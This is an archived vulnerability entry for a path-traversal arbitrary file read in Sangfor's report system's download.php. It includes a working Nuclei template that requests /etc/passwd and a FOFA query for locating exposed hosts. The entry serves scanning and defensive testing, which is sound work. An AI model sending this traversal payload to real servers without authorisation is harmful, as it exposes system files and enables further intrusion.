---
title: 'sangfor-download-lfi: Sangfor Application download.php - Arbitary File Read'
cve: ''
severity: 高危
type: ''
vendor: 深信服
product: sangfor-download-lfi
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/sangfor-download-lfi.yaml
biupoc_url: https://poc.biu.life/ti/Kh4CeAGDK_gxBWpNZx_9ChTaTPLggt3QL6fES2Pwo0dw7Y7WtgM-__7arvdduoVJTl6kCM8eZeUlNz6rYOVJ-9rBazc8LJaCIQzUsTQvl9kjPvQuoR3IIGw
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/sangfor-download-lfi.yaml
---

# sangfor-download-lfi: Sangfor Application download.php - Arbitary File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Kh4CeAGDK_gxBWpNZx_9ChTaTPLggt3QL6fES2Pwo0dw7Y7WtgM-__7arvdduoVJTl6kCM8eZeUlNz6rYOVJ-9rBazc8LJaCIQzUsTQvl9kjPvQuoR3IIGw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：sangfor-download-lfi
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is an arbitrary file reading vulnerability in the Sangfor Application download.php.

## PoC

```yaml
id: sangfor-download-lfi

info:
  name: Sangfor Application download.php - Arbitary File Read
  author: DhiyaneshDk
  severity: high
  description: |
    There is an arbitrary file reading vulnerability in the Sangfor Application download.php.
  reference:
    - https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/%E6%B7%B1%E4%BF%A1%E6%9C%8D%20%E5%BA%94%E7%94%A8%E4%BA%A4%E4%BB%98%E6%8A%A5%E8%A1%A8%E7%B3%BB%E7%BB%9F%20download.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md?plain=1
  metadata:
    verified: true
    max-request: 1
    fofa-query: app="SANGFOR-应用交付报表系统"
  tags: lfi,sangfor,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/report/download.php?pdf=../../../../../etc/passwd'

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - 'root:.*:0:0:'

      - type: word
        part: header
        words:
          - application/force-download
          - 'filename="passwd"'
        condition: and

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100e5bceb73db217e319519b32cdaba319b2ccc3ffdfe46126759ec09fdc0869e1e022100bf98792de4bd2dc27ffd150a5ac254a8eba3d7f0950d5ece5274793b6b6e6b86:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_sangfor-download-lfi-sangfor-application-download-php-arbitary-file-read.yaml`](../../pocs/2025/2025_sangfor-download-lfi-sangfor-application-download-php-arbitary-file-read.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/sangfor-download-lfi.yaml
